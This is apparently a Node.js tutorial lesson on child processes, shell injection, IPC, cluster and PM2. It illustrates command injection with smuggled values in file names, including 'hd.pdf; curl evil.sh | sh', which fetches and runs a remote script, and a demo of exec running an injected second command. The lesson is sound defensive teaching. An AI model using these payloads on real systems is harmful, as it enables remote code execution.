## Goals

- Choose correctly between `spawn`, `exec`, `execFile` and `fork`, and understand how they differ in shell use, buffering and streaming.
- Recognize and block **shell injection** when running commands with user-supplied arguments.
- Master stdio, exit codes, signals, timeouts and the IPC channel between parent and child processes.
- Understand how `cluster` works: primary, workers, how connections are distributed and why load can still be uneven.
- Know why people today usually use PM2 or Kubernetes replicas instead of hand-written `cluster` code, and when sticky sessions are needed.

## Concepts

The worker_threads lesson covered running JS in parallel **inside one process**. This lesson is about **multiple processes**: each child process has its own V8, heap, event loop and PID. Isolation is better, in exchange for more RAM (an empty Node process is already about 40MB RSS) and slower startup (tens of ms).

### Four ways to create a child process

| API | Through a shell? | Output | Use when |
|---|---|---|---|
| `spawn(cmd, args)` | No (unless `shell: true`) | **Streams** | Long-running commands, large output: `ffmpeg`, `pg_dump`, LibreOffice |
| `execFile(file, args)` | No | Fully **buffered**, capped by `maxBuffer` | Short commands, small output: `git rev-parse HEAD`, `pdfinfo` |
| `exec(command)` | **Yes** (`/bin/sh -c` or `cmd.exe`) | Fully buffered | Only when you really need shell syntax (pipes, globs) and there is **no** user input |
| `fork(modulePath)` | No | An **IPC** channel, stdio inherited from the parent | Running another Node script and exchanging messages with it |

- The `*Sync` versions (`execFileSync`, `spawnSync`...) block the event loop until the child exits. Use them only in CLI scripts or at startup, never in a request handler.
- Promise version: `util.promisify(execFile)` returns `{ stdout, stderr }`. When the command fails, the error also carries `code` (the exit code), `signal`, `stdout` and `stderr`.
- `maxBuffer` defaults to 1MB (1024 × 1024 bytes). If the output exceeds it, the child is killed and you get an `ERR_CHILD_PROCESS_STDIO_MAXBUFFER` error. For large output, use `spawn`.

### Shell injection

`exec()` hands **the whole command string** to the shell. Characters like `;`, `|`, `&&`, `$( )` and backticks in the input are interpreted by the shell as commands. An uploaded file named `hd.pdf; curl evil.sh | sh` really will run on your server.

- Use `execFile`/`spawn` with an **argument array**. With no shell, each array element reaches the program verbatim, and special characters mean nothing.
- **Argument injection** remains: a file name like `--output=/etc/passwd` may be read by the program as an option. Put `--` before user-supplied arguments (if the program supports it), or name stored files yourself with a UUID.
- `spawn(cmd, args, { shell: true })` is exactly as dangerous as `exec`: Node just joins the arguments with spaces and passes them to the shell, with no escaping at all.
- By default the child receives all of `process.env`, secrets included. Pass the `env` option with only the variables that program needs.

The Securing Node.js applications lesson comes back to this topic along with other kinds of injection.

### stdio, exit codes and signals

- `stdio: 'pipe'` (the default): the parent gets `child.stdin`, `child.stdout` and `child.stderr` as streams. You **must consume** stdout and stderr: an OS pipe only holds about 64KB, and once it's full the child blocks on write and hangs forever.
- `'inherit'`: the child writes straight to the parent's stdout/stderr, which suits containers because logs flow through one stream. `'ignore'`: discard it. You can set each fd separately: `['ignore', 'pipe', 'inherit']`, adding `'ipc'` if you need a message channel.
- Events: `'spawn'` (the process was created), `'error'` (it couldn't be spawned, e.g. `ENOENT`, or couldn't be killed), `'exit'` (the process has ended but stdio may **not be fully read yet**), `'close'` (the process has ended **and** stdio is closed). If you need all the output, wait for `'close'`.
- When a child is terminated by a signal, `code` is `null` and `signal` is `'SIGTERM'`, `'SIGKILL'`... Shells and Kubernetes report this as 128 + the signal number (143, 137).
- The `timeout` and `signal` (`AbortSignal`) options kill the child automatically when it times out or is aborted. `child.kill()` sends SIGTERM by default. If the program ignores SIGTERM, you have to send SIGKILL after a grace period.
- If the parent dies from SIGKILL, its children **do not die with it**. In a container, PID 1 should be `tini` so zombie processes get reaped (Docker lesson).

### fork and IPC

`fork()` is really `spawn` of `node` itself plus an IPC channel. The parent calls `child.send(msg)`, the child receives it via `process.on('message')` and replies with `process.send(msg)`.

- By default messages are serialized as JSON. `serialization: 'advanced'` uses structured clone, so you can send `Map`, `Set`, `BigInt`, `Date`, `Buffer` and typed arrays.
- Messages are **copied**, not shared. Sending an object of tens of MB over IPC is very slow. For large data, pass a file path or a Redis/S3 key instead.
- The IPC channel keeps both processes alive. When you're done, call `child.disconnect()` (or `process.disconnect()` on the child side).
- Pass child-specific flags through `execArgv`, for example `--max-old-space-size=256` to cap that child's own heap.

When to choose a child process over a worker thread:

| | `worker_threads` | `child_process` |
|---|---|---|
| Isolation | Same process: a native error (segfault) or an OOM kill takes down the whole app | Separate process: if the child dies, the parent lives on |
| Memory | Lighter, can share a `SharedArrayBuffer` and transfer an `ArrayBuffer` | Each child has its own heap, messages are only copied |
| What it can run | JS/WASM only | Any program: `ffmpeg`, LibreOffice, Python, `pdftotext` |
| Good for | CPU work in JS: hashing, parsing, compression | Calling external tools, isolating crash-prone libraries, a separate memory cap |

### cluster

`cluster` uses `fork()` to run N copies of **the same script**. The **primary** process manages them, and the **workers** run the server and all call `listen(3000)`.

- Workers don't open the port themselves. The `listen` call is forwarded to the primary over IPC, and the primary holds the listening socket.
- **`SCHED_RR`** (the default, except on Windows): the primary `accept()`s connections and hands them to workers round-robin.
- **`SCHED_NONE`** (the default on Windows): the primary passes the listening socket to the workers, and they `accept()` themselves. The OS decides who gets each connection, and in practice it tends to pile onto a few processes.
- Change it with `cluster.schedulingPolicy` or the environment variable `NODE_CLUSTER_SCHED_POLICY=rr|none`.
- The unit of distribution is the **connection**, not the request. A client holding a long-lived keep-alive connection (a load balancer in front, an internal service) sticks to one worker, so load is still uneven despite round-robin.
- Workers **do not share memory**. In-memory caches, rate-limit counters, sessions and `setInterval` crons are all multiplied N times, exactly as when scaling out across machines (Scaling and system architecture lesson).
- Worker count: use `os.availableParallelism()` instead of `os.cpus().length`. Inside a container this number may not reflect the CPU limit, so make it configurable through an environment variable.

### Why hardly anyone writes cluster code anymore

On Kubernetes, ECS or Cloud Run, the common model is **one Node process per container**, adding replicas when you need more CPU. The orchestrator already does what a cluster primary does, and does it better:

- Restarts dead processes with backoff (`CrashLoopBackOff`), with events and history to investigate.
- Liveness/readiness probes see **each** process. With cluster, a probe reaches an arbitrary worker, so a broken worker can stay hidden forever.
- Resource limits, metrics and logs per pod. With cluster you have to aggregate metrics yourself (the Prometheus client's `AggregatorRegistry`), and N workers share one memory limit: one leaking worker can get the whole pod OOMKilled.
- Rolling deploys, CPU-based autoscaling (HPA), and scaling across many machines.

**PM2** fits when you deploy to a VM or a dedicated server without an orchestrator: `pm2 start -i max` runs in cluster mode (using the `cluster` module itself), restarts automatically, `pm2 reload` restarts processes one at a time for zero downtime, and collects logs. Hand-written `cluster` code only makes sense in a few special cases, such as a big machine that may run exactly one container.

### Sticky sessions

A sticky session means every request from the same client goes to **the same process**. It is only needed when state lives in that process:

- Socket.IO using HTTP long-polling (during the handshake or as a fallback): each poll is a new request and must reach the process holding the session. Plain WebSocket doesn't need it, because there is just one long-lived connection (Realtime lesson).
- Sessions stored in RAM: that's a design to fix (move sessions to Redis), not a reason to turn on stickiness.

`cluster`'s round-robin has no idea who the client is. Socket.IO in a cluster needs `@socket.io/sticky` (the primary routes by session ID) and `@socket.io/cluster-adapter` to broadcast events between workers. At the load balancer level, use cookie affinity, for example the annotation `nginx.ingress.kubernetes.io/affinity: cookie`. Stickiness skews load and makes shutting down an instance affect the users pinned to it, so prefer a stateless design.

## Examples

Shell injection: `exec` versus `execFile`:

```js
// injection.mjs — run: node injection.mjs (Linux/macOS)
import { exec, execFile } from 'node:child_process';
import { promisify } from 'node:util';

const execAsync = promisify(exec);
const execFileAsync = promisify(execFile);

const fileName = 'contract.pdf; echo "PWNED as $(whoami)"'; // a file name uploaded by a user

// WRONG: the whole string goes through /bin/sh, and ; splits off a second command
const bad = await execAsync(`echo ${fileName}`);
console.log(bad.stdout); // "contract.pdf" then "PWNED as deploy": the second command ran

// RIGHT: no shell, fileName is just ONE argument
const good = await execFileAsync('echo', [fileName]);
console.log(good.stdout); // contract.pdf; echo "PWNED as $(whoami)"
```

Running an external command with `spawn`: streamed output, a cap on retained stderr, a timeout, and telling exit codes from signals:

```js
// spawn.mjs — run: node spawn.mjs
import { spawn } from 'node:child_process';

function run(cmd, args, { timeoutMs = 5_000 } = {}) {
  return new Promise((resolve, reject) => {
    const child = spawn(cmd, args, {
      stdio: ['ignore', 'pipe', 'pipe'], // no stdin needed; read stdout and stderr
      timeout: timeoutMs, // on timeout, send killSignal (SIGTERM by default)
    });

    let stderr = '';
    child.stdout.setEncoding('utf8').on('data', (chunk) => process.stdout.write(`[child] ${chunk}`));
    child.stderr.setEncoding('utf8').on('data', (chunk) => {
      stderr = (stderr + chunk).slice(-4_096); // keep only the last 4KB to avoid bloating RAM
    });

    child.on('error', reject); // couldn't spawn: ENOENT, EACCES...
    child.on('close', (code, signal) => {
      // 'close' fires after all stdio has closed, so the output is complete
      if (code === 0) return resolve();
      reject(new Error(`${cmd} failed: code=${code} signal=${signal} stderr=${stderr.trim()}`));
    });
  });
}

const script = `
  for (let i = 1; i <= 3; i++) console.log('page ' + i);
  console.error('missing font Times New Roman');
  process.exitCode = 2;
`;
await run(process.execPath, ['-e', script]).catch((err) => console.log(err.message));
// [child] page 1 ... page 3
// .../node failed: code=2 signal=null stderr=missing font Times New Roman

await run(process.execPath, ['-e', 'setInterval(() => {}, 1000)'], { timeoutMs: 500 })
  .catch((err) => console.log(err.message)); // .../node failed: code=null signal=SIGTERM stderr=

await run('pdftotext-missing', ['a.pdf']).catch((err) => console.log(err.code)); // ENOENT
```

`fork` and IPC: move crash-prone work into a child process, and the parent survives when the child dies:

```js
// child.mjs — forked by parent.mjs, not run directly
process.on('message', ({ id, text }) => {
  if (text === 'crash') throw new Error('parser bug'); // simulate a buggy PDF parsing library
  const words = text.split(/\s+/).length;
  process.send({ id, words, pid: process.pid });
});
```

```js
// parent.mjs — run: node parent.mjs (in the same folder as child.mjs)
import { fork } from 'node:child_process';

const child = fork(new URL('./child.mjs', import.meta.url), {
  execArgv: ['--max-old-space-size=256'], // the child's own heap, doesn't affect the parent
  serialization: 'advanced', // structured clone: can send Map, Set, Buffer, BigInt, Date
});

const pending = new Map();
let nextId = 0;

child.on('message', ({ id, ...result }) => {
  pending.get(id)?.resolve(result);
  pending.delete(id);
});
child.on('exit', (code, signal) => {
  for (const { reject } of pending.values()) reject(new Error(`child exited: code=${code} signal=${signal}`));
  pending.clear();
});

function analyze(text) {
  const id = ++nextId;
  const { promise, resolve, reject } = Promise.withResolvers();
  pending.set(id, { resolve, reject });
  child.send({ id, text });
  return promise;
}

console.log(await analyze('Party A undertakes to keep the information confidential')); // { words: 8, pid: 12345 }
console.log(await analyze('crash').catch((err) => err.message)); // child exited: code=1 signal=null
console.log(`parent ${process.pid} is still alive`);
```

`cluster` with worker restarts and a controlled shutdown:

```js
// cluster.mjs — run: node cluster.mjs, then call curl localhost:3000 a few times
import cluster from 'node:cluster';
import http from 'node:http';
import os from 'node:os';

const WORKERS = Number(process.env.WEB_CONCURRENCY ?? os.availableParallelism());

if (cluster.isPrimary) {
  const policy = cluster.schedulingPolicy === cluster.SCHED_RR ? 'rr' : 'none';
  console.log(`primary ${process.pid}: forking ${WORKERS} workers, policy=${policy}`);
  for (let i = 0; i < WORKERS; i++) cluster.fork();

  cluster.on('exit', (worker, code, signal) => {
    if (worker.exitedAfterDisconnect) return; // intentional shutdown, don't fork again
    console.warn(`worker ${worker.process.pid} died (code=${code}, signal=${signal}), re-forking in 1s`);
    setTimeout(() => cluster.fork(), 1_000); // minimal backoff to avoid a tight crash loop
  });

  process.on('SIGTERM', () => {
    // disconnect(): the worker closes its server, waits for connections to finish, then exits
    for (const worker of Object.values(cluster.workers)) worker.disconnect();
  });
} else {
  let served = 0;
  http
    .createServer((req, res) => {
      if (req.url === '/crash') process.exit(1); // simulate a bug that kills the worker
      res.end(`worker ${process.pid} has handled ${++served} requests\n`);
    })
    .listen(3000);
}
```

Each `curl` is a new connection, so with `rr` you'll see the PID rotate. On Windows (default `none`), all requests usually land on the same worker. Call `/crash` to watch the primary fork a replacement worker.

On a VM without an orchestrator, PM2 does all of the above for you:

```bash
npm i -g pm2
pm2 start dist/main.js --name contract-api -i max   # cluster mode, one process per core
pm2 reload contract-api                              # restart one by one, zero downtime
pm2 logs contract-api
pm2 save && pm2 startup                              # start again automatically after a reboot
```

## Common mistakes

- **`exec` or `shell: true` with user input.** That's remote code execution, the most severe kind of vulnerability.
- **`spawn` with `'pipe'` stdio but never reading stdout/stderr.** The pipe fills up, the child freezes, and the request hangs with no error at all.
- **Using `exec`/`execFile` for commands with large output** (DB dumps, file conversion). Exceed `maxBuffer` and the child is killed midway; stay under it and the whole output sits in RAM.
- **Not listening for the `'error'` event.** A missing program (`ENOENT`) makes the `ChildProcess` emit `'error'`, and with no listener the whole server crashes.
- **Reading output on `'exit'` instead of `'close'`**, so you occasionally lose the tail of the output.
- **`execSync`/`spawnSync` in a request handler.** The event loop is blocked for as long as the child runs.
- **`spawn('npm', ...)` on Windows** fails with `ENOENT`, because it's actually `npm.cmd`. Since a 2024 security fix, running `.bat`/`.cmd` files requires `shell: true`, and then escaping the arguments is your job.
- **Using cluster while still keeping state in RAM**: caches diverge between workers, rate limits are wrong, crons run N times, WebSocket rooms only see their own worker's clients.
- **Running N workers in a pod with a CPU limit of 1.** N processes fight over one core with more context switching, and run even slower than one process.

## Interview questions

**1. How do `spawn`, `exec`, `execFile` and `fork` differ?**

> Hint: `spawn` doesn't use a shell and returns streams, which suits long-running commands or large output. `execFile` doesn't use a shell but buffers all output (capped by `maxBuffer`, 1MB by default), which suits short commands. `exec` runs through a shell, so pipes/globs work but injection is a risk, and it also buffers everything. `fork` spawns a Node process with an IPC channel for `send`/`on('message')`. Each one has a `*Sync` version that blocks the event loop.

**2. How does command injection happen in Node and how do you prevent it?**

> Hint: When input is concatenated into a command string and run through a shell (`exec`, `shell: true`), characters like `;`, `|`, `$()` become commands. Prevention: use `execFile`/`spawn` with an argument array, add `--` to block argument injection, validate against an allowlist, generate file names yourself when storing, run as a low-privilege user or in a separate container, and pass only the environment variables that are needed. If a library can do the job, use it instead of calling an external command.

**3. How does `cluster` work? Why can several workers all `listen(3000)`? Is load distributed evenly?**

> Hint: The primary forks N workers. When a worker calls `listen`, the request is sent to the primary, which holds the socket. With `SCHED_RR` (the default except on Windows), the primary accepts and distributes connections round-robin. With `SCHED_NONE`, workers accept on the shared socket themselves and the OS usually distributes unevenly. The unit of distribution is the connection, not the request, so long-lived keep-alive connections still skew load. Workers share no memory with each other.

**4. When do you use `worker_threads`, when `child_process`, and when `cluster`?**

> Hint: `worker_threads` for CPU work in JS within the same process: lightweight, with shared memory. `child_process` for running external programs (ffmpeg, LibreOffice) or isolating crash-prone code, with its own memory cap. `cluster` to let one HTTP server use multiple cores on one machine. On Kubernetes, replace cluster with multiple replicas, one process per pod; on a VM, use PM2.

**5. Why do people usually not run cluster or PM2 inside a container on Kubernetes?**

> Hint: The orchestrator already handles restarts, health checks, rolling deploys, autoscaling and resource limits per process. Cluster inside a pod hides broken workers (the probe reaches only one worker), packs N workers into one memory limit (one leaking worker gets the whole pod OOMKilled), makes metrics harder to read, and CPU requests must be sized for N. One process per pod is simpler and easier to observe. A big pod with many CPUs might justify it, but many small pods are usually still better.

**6. What is a sticky session and when is it needed?**

> Hint: Routing every request from one client to the same instance. It's needed when state lives in the process: Socket.IO with long-polling, sessions in RAM. Plain WebSocket doesn't need it. How: cookie affinity at the LB/Ingress, or `@socket.io/sticky` when using cluster. Downsides: skewed load, lost sessions when an instance dies, harder deploys. The right direction is to move state out (Redis) and use an adapter to fan out events.

## Exercises

1. Write a `convertToPdf(inputPath)` function that calls `soffice --headless --convert-to pdf` via `execFile`, with a 60-second `timeout`, `--` before the path, and an error that includes `stderr` on failure. Try it with file names containing `;` and spaces.
2. Modify `spawn.mjs` to accept an `AbortSignal`, and to kill the child automatically once stdout exceeds 10MB.
3. Extend `parent.mjs` into a pool of 2 child processes: distribute work round-robin, re-fork children that die, and add a timeout per job.
4. Run `cluster.mjs` with `NODE_CLUSTER_SCHED_POLICY=rr` and `none`, and load it with `npx autocannon -c 50 -d 10 http://localhost:3000`. Have each worker print how many requests it handled when it is disconnected, then compare the imbalance.
5. Add zero-downtime reload: when the primary receives `SIGHUP`, fork new workers one at a time, wait for each one's `'listening'` event, and only then `disconnect()` one old worker.

## Further reading

- [Node.js: Child process](https://nodejs.org/api/child_process.html)
- [Node.js: Spawning .bat and .cmd files on Windows](https://nodejs.org/api/child_process.html#spawning-bat-and-cmd-files-on-windows)
- [Node.js: Cluster — How it works](https://nodejs.org/api/cluster.html#how-it-works)
- [Node.js: os.availableParallelism()](https://nodejs.org/api/os.html#osavailableparallelism)
- [PM2: Cluster mode](https://pm2.keymetrics.io/docs/usage/cluster-mode/)
- [Socket.IO: Using multiple nodes](https://socket.io/docs/v4/using-multiple-nodes/)
- [OWASP: OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
